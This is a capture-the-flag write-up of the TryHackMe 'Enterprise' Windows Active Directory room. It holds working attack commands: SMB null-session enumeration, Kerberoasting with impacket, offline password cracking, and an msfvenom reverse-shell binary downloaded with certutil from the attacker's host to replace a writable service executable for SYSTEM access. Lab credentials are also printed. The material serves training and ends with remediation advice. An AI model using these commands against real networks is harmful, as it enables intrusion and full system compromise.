# ENTERPRISE CTF WRITE-UP

[![Platform: TryHackMe](https://img.shields.io/badge/Platform-TryHackMe-red?logo=tryhackme&logoColor=white)](https://tryhackme.com)
[![Room: Enterprise](https://img.shields.io/badge/Room-Enterprise-blue)](https://tryhackme.com/room/enterprise)
[![Difficulty: Hard](https://img.shields.io/badge/Difficulty-Hard-orange)](#)
[![Type: CTF Write-Up](https://img.shields.io/badge/Type-CTF%20Write--Up-blue)](#)
[![Status: Completed](https://img.shields.io/badge/Status-Completed-success)](#)

**Platform:** [TryHackMe](https://tryhackme.com)  
**Room:** [Enterprise](https://tryhackme.com/room/enterprise)  
**Difficulty:** Hard  
**Date:** 05.12.2026  
**Version:** 1.0  
**Author:** [fondgard](https://github.com/fondgard)  

**[Download Original PDF: ENTERPRISE CTF WRITE-UP.pdf](./ENTERPRISE%20CTF%20WRITE-UP.pdf)**

> **DISCLAIMER:**  
> This write-up documents an authorized exercise on the isolated TryHackMe "Enterprise" machine (`10.114.163.72` / `enterprise.thm`). All work stayed within the TryHackMe lab scope for educational research, without Denial-of-Service testing or interaction with external production systems.  
>
> **Data Protection & Classification (EU/GDPR):** Target hosts, accounts, credentials, files, and the OSINT challenge repositories (`Enterprise-THM`, `Nik-enterprise-dev`) are synthetic TryHackMe lab data. No personal data under GDPR (Regulation (EU) 2016/679) was accessed or processed. Classification: `TLP:CLEAR`.

---

## Contents
- [Introduction](#introduction)
- [Enumeration](#enumeration)
  - [Initial Reconnaissance](#initial-reconnaissance)
  - [SMB and Information Gathering](#smb-and-information-gathering)
  - [GitHub Investigation](#github-investigation)
- [Initial Access](#initial-access)
  - [Kerberoasting](#kerberoasting)
  - [Access via RDP](#access-via-rdp)
- [Privilege Escalation](#privilege-escalation)
  - [Obtaining SYSTEM](#obtaining-system)
- [Conclusion](#conclusion)

---

## Introduction

Enterprise is a Hard-rated Windows Active Directory machine on TryHackMe. Completing it requires chaining multiple misconfigurations across SMB, public GitHub commit history, Kerberos service tickets, and Windows service permissions.

## Enumeration

### Initial Reconnaissance

I ran a full TCP port scan with Nmap to identify open services on the target:

```shell
nmap -sC -sV -p- 10.114.163.72
```

![Figure 1](images/image1.png "Nmap port and service scan output")   
*Figure 1. Nmap port and service scan output*

Along with standard Active Directory ports (`53`, `88`, `389`, `445`), the host exposes `3389` (RDP) and an HTTP service on `7990` showing an Atlassian login page.

### SMB and Information Gathering

Next, I listed SMB shares with a null session and checked which non-default shares allowed anonymous access (`Docs` and `Users`):

```shell
smbclient -L //enterprise.thm -N
```

![Figure 2](images/image2.png "Anonymous SMB share enumeration")   
*Figure 2. Anonymous SMB share enumeration*

Connecting to `Docs` turned up two encrypted Office documents that I could not open:

```shell
smbclient //10.114.163.72/Docs -N
smb: \> ls
smb: \> get RSA-Secured-Credentials.xlsx
smb: \> get RSA-Secured-Document-PII.docx
```

I switched to the `Users` share and found a saved PowerShell `PSReadLine` history file under `LAB-ADMIN`:

```shell
smbclient //10.114.163.72/Users -N
smb: \> cd LAB-ADMIN
smb: \> cd AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\
smb: \> ls
smb: \> get Consolehost_history.txt
```

![Figure 3](images/image3.png "Contents of Consolehost_history.txt")   
*Figure 3. Contents of Consolehost_history.txt*

The history file contained a username and password (`replication:101RepAdmin123!!`), but those credentials were invalid on the target and led nowhere.

### GitHub Investigation

With SMB exhausted, I checked the HTTP service on port `7990`. The login screen included a banner telling employees that the organization was moving to GitHub:

![Figure 4](images/image4.png "Atlassian login page with GitHub migration reminder")   
*Figure 4. Atlassian login page with GitHub migration reminder*

Searching GitHub via Google dorking turned up [this](https://github.com/Enterprise-THM/About-Us) `About-Us` repository under `Enterprise-THM`. Looking through related accounts led to `Nik-enterprise-dev` and a PowerShell repository (`mgmtScript.ps1`). The latest commit contained nothing sensitive, so I checked the commit history and found an earlier commit (`bc40c9f`) with hardcoded domain credentials:

![Figure 5](images/image5.png "Hardcoded credentials found in GitHub commit bc40c9f")   
*Figure 5. Hardcoded credentials found in GitHub commit bc40c9f*

## Initial Access

### Kerberoasting

Using `nik`'s credentials from commit `bc40c9f`, I ran `impacket-GetUserSPNs` to request a Kerberos TGS ticket for any Kerberoastable SPNs:

```shell
impacket-GetUserSPNs LAB.ENTERPRISE.THM/nik:'ToastyBoi!' -dc-ip 10.114.163.72 -request
```

![Figure 6](images/image6.png "Kerberoasting TGS ticket extraction using impacket-GetUserSPNs")   
*Figure 6. Kerberoasting TGS ticket extraction using impacket-GetUserSPNs*

The domain controller returned a `$krb5tgs$23$` service ticket for `bitbucket` (`HTTP/LAB-DC`). I saved the ticket to `hash.txt` and cracked it offline with John the Ripper using `rockyou.txt`:

```shell
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

![Figure 7](images/image7.png "Cracking the Kerberos TGS ticket with John the Ripper")   
*Figure 7. Cracking the Kerberos TGS ticket with John the Ripper*

John recovered the password (`littleredbucket`) in three seconds.

### Access via RDP

With `bitbucket`'s credentials, I logged in over RDP and found `user.txt` on the Desktop:

```shell
xfreerdp /u:bitbucket /p:'littleredbucket' /v:10.114.163.72 /dynamic-resolution /cert:ignore
```

![Figure 8](images/image8.png "RDP session as bitbucket showing user.txt on the Desktop")   
*Figure 8. RDP session as bitbucket showing user.txt on the Desktop*

## Privilege Escalation

From a PowerShell session as `bitbucket`, I enumerated installed services and found `zerotieroneservice` configured with an unquoted path:

```powershell
PS C:\Users\bitbucket> Get-WmiObject Win32_Service -Filter "Name='zerotieroneservice'" | Select-Object Name, PathName, StartMode

Name               PathName                                                        StartMode
----               --------                                                        ---------
zerotieroneservice C:\Program Files (x86)\Zero Tier\Zero Tier One\ZeroTier One.exe Auto
```

Running `Get-Acl` on `C:\Program Files (x86)\Zero Tier\Zero Tier One\` showed that `BUILTIN\Users` has `Write` permissions on the directory. Instead of relying on an unquoted-path binary drop (`ZeroTier.exe`), I could overwrite `ZeroTier One.exe` directly so the next service restart runs my binary as `NT AUTHORITY\SYSTEM`:

```powershell
PS C:\Users\bitbucket> Get-Acl -Path "C:\Program Files (x86)\Zero Tier\Zero Tier One\" | Format-List

Path   : Microsoft.PowerShell.Core\FileSystem::C:\Program Files (x86)\Zero Tier\Zero Tier One\
Owner  : NT AUTHORITY\SYSTEM
Group  : NT AUTHORITY\SYSTEM
Access : BUILTIN\Users Allow  Write, Synchronize
         NT SERVICE\TrustedInstaller Allow  FullControl
         NT SERVICE\TrustedInstaller Allow  268435456
         NT AUTHORITY\SYSTEM Allow  FullControl
         NT AUTHORITY\SYSTEM Allow  268435456
         BUILTIN\Administrators Allow  FullControl
         BUILTIN\Administrators Allow  268435456
         BUILTIN\Users Allow  ReadAndExecute, Synchronize
         BUILTIN\Users Allow  -1610612736
         CREATOR OWNER Allow  268435456
         APPLICATION PACKAGE AUTHORITY\ALL APPLICATION PACKAGES Allow  ReadAndExecute, Synchronize
         APPLICATION PACKAGE AUTHORITY\ALL APPLICATION PACKAGES Allow  -1610612736
         APPLICATION PACKAGE AUTHORITY\ALL RESTRICTED APPLICATION PACKAGES Allow  ReadAndExecute, Synchronize
         APPLICATION PACKAGE AUTHORITY\ALL RESTRICTED APPLICATION PACKAGES Allow  -1610612736
Audit  :
Sddl   : O:SYG:SYD:AI(A;OICIID;0x100116;;;BU)(A;ID;FA;;;S-1-5-80-956008885-3418522649-1831038044-1853292631-2271478464)(A;CIIOID;GA;;;S-1-5-80-956008885-3418522649-1831038044-1853292631-2271478464)(A;ID;FA;;;SY)(A;OICIIOID;GA;;;SY)(A;ID;FA;;;BA)(A;OICIIOID;GA;;;BA)(A;ID;0x1200a9;;;BU)(A;OICIIOID;GXGR;;;BU)(A;OICIIOID;GA;;;CO)(A;ID;0x1200a9;;;AC)(A;OICIIOID;GXGR;;;AC)(A;ID;0x1200a9;;;S-1-15-2-2)(A;OICIIOID;GXGR;;;S-1-15-2-2)
```

On Kali, I generated a Windows x64 reverse shell binary with `msfvenom` and served it over HTTP:

```shell
msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.137.57 LPORT=4444 -f exe -o Zero.exe
python3 -m http.server 8080
```

On the target, I downloaded `Zero.exe`, replaced `ZeroTier One.exe`, and restarted `zerotieroneservice`:

```powershell
certutil -urlcache -split -f http://192.168.137.57:8080/Zero.exe C:\Users\bitbucket\Downloads\Zero.exe
Copy-Item "C:\Users\bitbucket\Downloads\Zero.exe" "C:\Program Files (x86)\Zero Tier\Zero Tier One\ZeroTier One.exe" -Force
Restart-Service zerotieroneservice -Force
```

### Obtaining SYSTEM

With a Netcat listener active on port `4444` (`nc -lvnp 4444`), restarting the service returned an `NT AUTHORITY\SYSTEM` shell where I read `C:\Users\Administrator\Desktop\root.txt`:

![Figure 9](images/image9.png "Reverse shell as NT AUTHORITY\SYSTEM and root.txt verification")   
*Figure 9. Reverse shell as NT AUTHORITY\SYSTEM and root.txt verification*

## Conclusion

None of the steps in Enterprise relied on a software exploit. Initial access came from leaving hardcoded credentials in GitHub commit history and assigning a weak password to a Kerberoastable service account (`bitbucket`), while privilege escalation came from granting `BUILTIN\Users` write access to a service directory (`zerotieroneservice`).

In a production Active Directory environment, leaked secrets committed to Git should be rotated and purged from commit history, service accounts with SPNs should use long random passwords or Group Managed Service Accounts (gMSAs), and service folders and binary paths should restrict write access to administrators only.
